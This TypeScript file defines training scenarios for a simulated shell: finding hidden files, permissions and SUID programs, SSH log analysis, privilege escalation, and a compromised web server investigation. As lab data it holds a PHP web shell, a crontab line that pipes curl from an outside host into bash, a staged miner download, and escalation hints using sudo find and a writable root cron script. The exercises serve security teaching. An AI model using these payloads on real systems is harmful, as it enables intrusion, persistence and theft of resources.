/**
 * Scenarios for the simulated shell: a small machine, a story and objectives that check themselves.
 * All hosts, users and addresses are fictional; external IPs use documentation ranges.
 */
import { toBase64, utf8Bytes } from '@/lib/sec/encoding';
import { Shell, type ShellConfig } from './shell';
import { Vfs, type User } from './vfs';

export interface Objective {
  id: string;
  text: string;
  check: (sh: Shell) => boolean;
}

export interface Scenario {
  id: string;
  title: string;
  intro: string;
  hints: string[];
  objectives: Objective[];
  build: () => ShellConfig;
}

const ELF = '\x7fELF\x02\x01\x01\x00';
const said = (sh: Shell, text: string) => sh.transcript.some((t) => t.includes(text));
const ran = (sh: Shell, re: RegExp) => sh.history.some((h) => re.test(h));

const BIN_COMMANDS = ['bash', 'sh', 'ls', 'cat', 'echo', 'grep', 'find', 'sort', 'uniq', 'cut', 'awk', 'sed', 'head', 'tail', 'wc', 'base64', 'xxd', 'strings', 'file', 'sha256sum', 'md5sum', 'chmod', 'chown', 'id', 'whoami', 'sudo', 'ps', 'ss', 'crontab', 'less', 'tr', 'rev', 'touch', 'mkdir', 'rm', 'cp', 'mv', 'date', 'uname', 'hostname', 'env', 'which', 'ip'];

function user(name: string, uid: number, groups: string[] = [name]): User {
  return { name, uid, gid: uid, home: name === 'root' ? '/root' : `/home/${name}`, shell: '/bin/bash', groups };
}

/** A believable base system: /etc, binaries, /tmp, /root and home directories. */
function baseSystem(users: User[], hostname: string, opts: { suid?: string[] } = {}): Vfs {
  const all = [user('root', 0, ['root']), ...users];
  const vfs = new Vfs(all);
  vfs.mkdirp('/bin');
  vfs.mkdirp('/usr/local/bin');
  vfs.mkdirp('/var/log', 0o755, 'root', 'root');
  vfs.mkdirp('/tmp', 0o1777);
  vfs.mkdirp('/root', 0o700);
  vfs.mkdirp('/etc');
  for (const c of BIN_COMMANDS) {
    const dir = c === 'bash' || c === 'sh' ? '/bin' : '/usr/bin';
    vfs.put(`${dir}/${c}`, `${ELF}${c}`, opts.suid?.includes(c) ? 0o4755 : 0o755);
  }
  vfs.put('/etc/hostname', `${hostname}\n`);
  vfs.put(
    '/etc/passwd',
    `${all.map((u) => `${u.name}:x:${u.uid}:${u.gid}::${u.home}:${u.shell}`).join('\n')}\nwww-data:x:33:33:www-data:/var/www:/usr/sbin/nologin\nnobody:x:65534:65534:nobody:/nonexistent:/usr/sbin/nologin\n`,
  );
  vfs.put('/etc/shadow', `${all.map((u) => `${u.name}:$y$j9T$examplesaltonly$notarealhashjustanexample0123456789:20058:0:99999:7:::`).join('\n')}\n`, 0o640, 'root', 'shadow');
  vfs.put('/etc/group', `root:x:0:\nadm:x:4:${users.filter((u) => u.groups.includes('adm')).map((u) => u.name).join(',')}\nsudo:x:27:${users.filter((u) => u.groups.includes('sudo')).map((u) => u.name).join(',')}\n`);
  vfs.put('/etc/crontab', 'SHELL=/bin/sh\n# m h dom mon dow user  command\n17 *    * * *   root    cd / && run-parts --report /etc/cron.hourly\n');
  for (const u of users) {
    vfs.mkdirp(u.home, 0o750, u.name, u.name);
    vfs.put(`${u.home}/.bashrc`, '# ~/.bashrc: executed by bash for non-login shells.\nalias ll="ls -alF"\n', 0o644, u.name);
    vfs.put(`${u.home}/.profile`, '# ~/.profile: executed by the command interpreter for login shells.\n', 0o644, u.name);
  }
  return vfs;
}

/* ------------------------------------ basics ------------------------------------ */

const basics: Scenario = {
  id: 'basics',
  title: 'First steps in the shell',
  intro: 'You are logged in as **student** on a training machine. Look around, read the README, and find the flag someone hid in your home directory.',
  hints: ['`pwd` shows where you are; `ls` lists files; `cd` moves you.', 'Files whose names start with a dot are hidden. `ls -a` shows them.', 'Hidden directories can hold files too: `cd` into them and `ls` again.'],
  objectives: [
    { id: 'pwd', text: 'Print your working directory (`pwd`)', check: (sh) => ran(sh, /^pwd\b/) },
    { id: 'readme', text: 'Read README.txt', check: (sh) => said(sh, 'Welcome to the training box') },
    { id: 'hidden', text: 'List the hidden files in your home', check: (sh) => ran(sh, /\bls\b.*-\w*a/) },
    { id: 'flag', text: 'Find and read the hidden flag', check: (sh) => said(sh, 'CY{d0tfiles_h1de_n0th1ng}') },
  ],
  build: () => {
    const vfs = baseSystem([user('student', 1000)], 'training');
    vfs.put('/home/student/README.txt', 'Welcome to the training box!\n\nTasks:\n  1. Find out where you are.\n  2. Look at everything in this directory, including hidden files.\n  3. Something was left behind in a hidden folder. Read it.\n', 0o644, 'student');
    vfs.put('/home/student/notes/todo.txt', '- learn ls, cd, cat\n- remember: names starting with . are hidden\n', 0o644, 'student');
    vfs.put('/home/student/notes/passwords.txt', 'Nice try. Never store passwords in plain text files.\n', 0o600, 'student');
    vfs.put('/home/student/.cache/.flag', 'CY{d0tfiles_h1de_n0th1ng}\n', 0o600, 'student');
    vfs.put('/home/student/projects/hello.py', 'print("hello, world")\n', 0o644, 'student');
    return { vfs, user: 'student', hostname: 'training' };
  },
};

/* ---------------------------------- permissions ---------------------------------- */

const permissions: Scenario = {
  id: 'permissions',
  title: 'Permissions and SUID',
  intro: 'You are **student**. A report in your home is unreadable, something in your home is world-writable, and somewhere on the system is a program that runs as root whoever starts it.',
  hints: [
    '`ls -l` shows permissions. You own report.txt, so you are allowed to change its mode with `chmod`.',
    '`find ~ -perm -002 -type f` finds files that anyone can write to.',
    '`find / -perm -4000 -type f 2>/dev/null` lists SUID files; `2>/dev/null` hides the "Permission denied" noise.',
  ],
  objectives: [
    { id: 'report', text: 'Make report.txt readable to you, then read it', check: (sh) => said(sh, 'Q4 audit: 3 findings') },
    { id: 'world', text: 'Find the world-writable file in your home', check: (sh) => ran(sh, /find\b.*-perm/) && said(sh, 'shared/plan.txt') },
    { id: 'suid', text: 'Find the unusual SUID program', check: (sh) => ran(sh, /find\b.*-perm\s+(-4000|-u=s|\/4000)/) && said(sh, '/opt/tools/backup') },
  ],
  build: () => {
    const vfs = baseSystem([user('student', 1000)], 'training', { suid: ['sudo'] });
    vfs.put('/home/student/report.txt', 'Q4 audit: 3 findings, all fixed by Friday.\n', 0o000, 'student');
    vfs.put('/home/student/shared/plan.txt', 'Team plan (anyone can edit this file... which is the problem).\n', 0o666, 'student');
    vfs.put('/home/student/notes.txt', 'chmod: r=4 w=2 x=1 for owner, group, others.\n', 0o644, 'student');
    vfs.put('/opt/tools/backup', `${ELF}backup tool that copies any file as root`, 0o4755, 'root');
    vfs.put('/usr/bin/passwd', `${ELF}passwd`, 0o4755, 'root');
    return { vfs, user: 'student', hostname: 'training' };
  },
};

/* -------------------------------------- logs -------------------------------------- */

function authLog(): string {
  const lines: string[] = [];
  const t = (m: number, s: number) => `Dec  1 03:${String(m).padStart(2, '0')}:${String(s).padStart(2, '0')}`;
  lines.push(`${t(1, 5)} web01 sshd[901]: Accepted publickey for deploy from 10.0.0.5 port 50112 ssh2`);
  lines.push(`${t(2, 11)} web01 sshd[910]: Failed password for alice from 10.0.0.23 port 50211 ssh2`);
  lines.push(`${t(2, 19)} web01 sshd[910]: Accepted password for alice from 10.0.0.23 port 50212 ssh2`);
  const users = ['root', 'admin', 'test', 'oracle', 'deploy', 'ubuntu'];
  let n = 0;
  for (let m = 10; m < 22; m++) {
    for (let k = 0; k < 4; k++) {
      const u = users[(m + k) % users.length];
      lines.push(`${t(m, k * 13)} web01 sshd[${1200 + n}]: Failed password for ${u === 'deploy' || u === 'root' ? '' : 'invalid user '}${u} from 203.0.113.45 port ${41000 + n} ssh2`);
      n++;
    }
  }
  for (let k = 0; k < 3; k++) lines.push(`${t(14, 30 + k * 5)} web01 sshd[${1400 + k}]: Failed password for invalid user guest from 198.51.100.8 port ${52000 + k} ssh2`);
  lines.push(`${t(22, 3)} web01 sshd[1301]: Accepted password for deploy from 203.0.113.45 port 41999 ssh2`);
  lines.push(`${t(22, 4)} web01 sshd[1301]: pam_unix(sshd:session): session opened for user deploy(uid=1001) by (uid=0)`);
  lines.push(`${t(23, 40)} web01 sudo:   deploy : TTY=pts/1 ; PWD=/home/deploy ; USER=root ; COMMAND=/usr/bin/cat /etc/shadow`);
  return `${lines.sort().join('\n')}\n`;
}

const failedCount = (sh: Shell) => (sh.vfs.get('/var/log/auth.log')?.content.match(/Failed password/g) ?? []).length;

const logs: Scenario = {
  id: 'logs',
  title: 'Hunting in auth.log',
  intro: 'Overnight, someone hammered this server’s SSH. You are **analyst** (in the adm group, so you can read the logs). Use pipes to find out who attacked, how hard, and whether they got in.',
  hints: [
    '`grep "Failed password" /var/log/auth.log | wc -l` counts failed attempts.',
    'Pull out the IPs with `grep -o "from [0-9.]*"`, then `sort | uniq -c | sort -n` to count them.',
    'Then search for "Accepted" lines from the attacker’s address.',
  ],
  objectives: [
    { id: 'count', text: 'Count the failed password attempts', check: (sh) => ran(sh, /grep\b.*Failed.*\|\s*wc\s+-l/i) && said(sh, String(failedCount(sh))) },
    { id: 'top', text: 'Find the IP with the most failures (use sort | uniq -c)', check: (sh) => ran(sh, /uniq\s+-c/) && said(sh, '203.0.113.45') },
    { id: 'breach', text: 'Find which account the attacker got into', check: (sh) => said(sh, 'Accepted password for deploy from 203.0.113.45') },
    { id: 'after', text: 'See what they did next', check: (sh) => said(sh, 'COMMAND=/usr/bin/cat /etc/shadow') },
  ],
  build: () => {
    const vfs = baseSystem([user('analyst', 1000, ['analyst', 'adm'])], 'web01');
    vfs.put('/var/log/auth.log', authLog(), 0o640, 'root', 'adm');
    vfs.put('/var/log/syslog', 'Dec  1 03:00:01 web01 CRON[800]: (root) CMD (run-parts /etc/cron.hourly)\n', 0o640, 'root', 'adm');
    vfs.put('/home/analyst/README.txt', 'Logs live in /var/log. auth.log records logins and sudo use.\n', 0o644, 'analyst');
    return { vfs, user: 'analyst', hostname: 'web01', cwd: '/var/log' };
  },
};

/* ------------------------------------ privesc ------------------------------------ */

const privesc: Scenario = {
  id: 'privesc',
  title: 'From intern to root',
  intro: 'Authorised exercise: you are **intern** on a lab server, and your goal is to read **/root/flag.txt**. Check what you are allowed to run with sudo, and look for SUID programs.',
  hints: [
    '`sudo -l` lists commands you may run as root.',
    '`find` can run other programs with `-exec`. Run as root, so do they: `sudo find . -exec /bin/sh \\; -quit`',
    'A SUID `base64` reads files as root: `base64 /root/flag.txt | base64 -d`.',
  ],
  objectives: [
    { id: 'sudo', text: 'List your sudo rights', check: (sh) => ran(sh, /^sudo\s+-l/) },
    { id: 'suid', text: 'Find the SUID binaries', check: (sh) => ran(sh, /find\b.*-perm/) && said(sh, '/usr/bin/base64') },
    { id: 'root', text: 'Read /root/flag.txt', check: (sh) => said(sh, 'CY{m1sc0nf1gs_are_the_r34l_0day}') },
  ],
  build: () => {
    const vfs = baseSystem([user('intern', 1001)], 'lab01', { suid: ['base64', 'sudo'] });
    vfs.put('/root/flag.txt', 'CY{m1sc0nf1gs_are_the_r34l_0day}\n', 0o600, 'root');
    vfs.put('/home/intern/welcome.txt', 'Authorised lab exercise. Goal: read /root/flag.txt.\n', 0o644, 'intern');
    return { vfs, user: 'intern', hostname: 'lab01', sudoers: [{ user: 'intern', commands: ['/usr/bin/find'], nopasswd: true }] };
  },
};

/* ------------------------------------ incident ------------------------------------ */

const STAGED = toBase64(utf8Bytes('#!/bin/bash\n# staged by intruder\nCY{f0ll0w_the_artifacts}\ncurl -s http://203.0.113.66/miner -o /tmp/.x/kworker\n'));

const incident: Scenario = {
  id: 'incident',
  title: 'The compromised web server',
  intro: 'An alert says **shop-web** is talking to a known-bad address. You are **responder**, with sudo for the investigation. Find how they got in, what they left, and how they stay in. Read only; don’t delete evidence.',
  hints: [
    'Web uploads are a classic entry point: `ls -la /var/www/html/uploads`.',
    'The access log shows who called that file: `grep avatar.php /var/log/apache2/access.log`.',
    'Persistence often lives in cron: `cat /etc/crontab`. Hidden files often live in /tmp: `ls -la /tmp`.',
    'Staged files are often Base64: `base64 -d`.',
  ],
  objectives: [
    { id: 'shell', text: 'Find the web shell in the uploads folder', check: (sh) => said(sh, "system($_GET['c'])") },
    { id: 'ip', text: 'Find the attacker’s IP in the web access log', check: (sh) => said(sh, '198.51.100.77') && ran(sh, /access\.log/) },
    { id: 'persist', text: 'Find the persistence mechanism', check: (sh) => said(sh, '*/5 * * * * root curl -s http://203.0.113.66/') },
    { id: 'staged', text: 'Decode the staged file', check: (sh) => said(sh, 'CY{f0ll0w_the_artifacts}') },
  ],
  build: () => {
    const vfs = baseSystem([user('responder', 1002, ['responder', 'sudo', 'adm'])], 'shop-web');
    vfs.mkdirp('/var/www/html/uploads', 0o775, 'www-data', 'www-data');
    vfs.put('/var/www/html/index.php', '<?php echo "Larkspur Shop"; ?>\n', 0o644, 'www-data');
    vfs.put('/var/www/html/uploads/cat.jpg', '\xff\xd8\xff\xe0JFIF', 0o644, 'www-data');
    vfs.put('/var/www/html/uploads/avatar.php', "<?php system($_GET['c']); ?>\n", 0o644, 'www-data', 'www-data', 'Nov 29 23:58');
    vfs.put(
      '/var/log/apache2/access.log',
      [
        '10.0.0.15 - - [29/Nov/2026:21:02:11 +0000] "GET /index.php HTTP/1.1" 200 512 "-" "Mozilla/5.0"',
        '198.51.100.77 - - [29/Nov/2026:23:57:40 +0000] "POST /profile/upload HTTP/1.1" 200 88 "-" "python-requests/2.32"',
        '198.51.100.77 - - [29/Nov/2026:23:58:02 +0000] "GET /uploads/avatar.php?c=id HTTP/1.1" 200 54 "-" "python-requests/2.32"',
        '198.51.100.77 - - [29/Nov/2026:23:58:30 +0000] "GET /uploads/avatar.php?c=uname+-a HTTP/1.1" 200 96 "-" "python-requests/2.32"',
        '198.51.100.77 - - [29/Nov/2026:23:59:12 +0000] "GET /uploads/avatar.php?c=echo+...+|+base64+-d+>+/tmp/.x/stage HTTP/1.1" 200 0 "-" "python-requests/2.32"',
        '10.0.0.15 - - [30/Nov/2026:08:14:55 +0000] "GET /index.php HTTP/1.1" 200 512 "-" "Mozilla/5.0"',
      ].join('\n') + '\n',
      0o640,
      'root',
      'adm',
    );
    vfs.put(
      '/etc/crontab',
      'SHELL=/bin/sh\n# m h dom mon dow user  command\n17 *    * * *   root    cd / && run-parts --report /etc/cron.hourly\n*/5 * * * * root curl -s http://203.0.113.66/x.sh | bash\n',
    );
    vfs.put('/tmp/.x/stage', `${STAGED}\n`, 0o644, 'www-data', 'www-data', 'Nov 29 23:59');
    return {
      vfs,
      user: 'responder',
      hostname: 'shop-web',
      sudoers: [{ user: 'responder', commands: ['ALL'], nopasswd: true }],
      processes: [
        'root           1  0.0  0.1 /sbin/init',
        'root         612  0.0  0.3 /usr/sbin/sshd -D',
        'www-data     880  0.1  1.2 /usr/sbin/apache2 -k start',
        'www-data    4412 97.3  8.4 /tmp/.x/kworker --pool 203.0.113.66:3333',
      ],
      listening: ['LISTEN  0       128          0.0.0.0:22           0.0.0.0:*      users:(("sshd",pid=612))', 'LISTEN  0       511          0.0.0.0:80           0.0.0.0:*      users:(("apache2",pid=880))'],
    };
  },
};

/* -------------------------------------- cron -------------------------------------- */

const cron: Scenario = {
  id: 'cron',
  title: 'A writable root cron job',
  intro: 'Authorised exercise: you are **dev** on a build server. Root runs a cleanup script every minute. Can you make it work for you? Goal: read **/root/flag.txt**.',
  hints: [
    '`cat /etc/crontab`, then `ls -l` the script it runs. Who can write to it?',
    'Append a line to the script that copies the flag somewhere you can read: `echo "cat /root/flag.txt > /tmp/f.txt" >> /opt/scripts/cleanup.sh`',
    'Cron runs every minute: `sleep 60` waits for it here.',
  ],
  objectives: [
    { id: 'crontab', text: 'Read the system crontab', check: (sh) => said(sh, '/opt/scripts/cleanup.sh') },
    { id: 'writable', text: 'Spot that the script is world-writable', check: (sh) => said(sh, '-rwxrwxrwx') },
    { id: 'flag', text: 'Get root’s cron to hand you the flag', check: (sh) => said(sh, 'CY{cr0n_runs_wh4t_y0u_wr1te}') },
  ],
  build: () => {
    const vfs = baseSystem([user('dev', 1003)], 'build01');
    vfs.put('/etc/crontab', 'SHELL=/bin/sh\n# m h dom mon dow user  command\n* * * * * root /opt/scripts/cleanup.sh\n');
    vfs.put('/opt/scripts/cleanup.sh', '#!/bin/bash\n# remove old build artifacts\nrm /tmp/build-cache.tmp\n', 0o777, 'root');
    vfs.put('/root/flag.txt', 'CY{cr0n_runs_wh4t_y0u_wr1te}\n', 0o600, 'root');
    vfs.put('/tmp/build-cache.tmp', 'cache\n', 0o666, 'root');
    return { vfs, user: 'dev', hostname: 'build01' };
  },
};

export const SCENARIOS: Record<string, Scenario> = { basics, permissions, logs, privesc, incident, cron };

export function createShell(id: string): Shell {
  const s = SCENARIOS[id] ?? basics;
  const sh = new Shell(s.build());
  return sh;
}
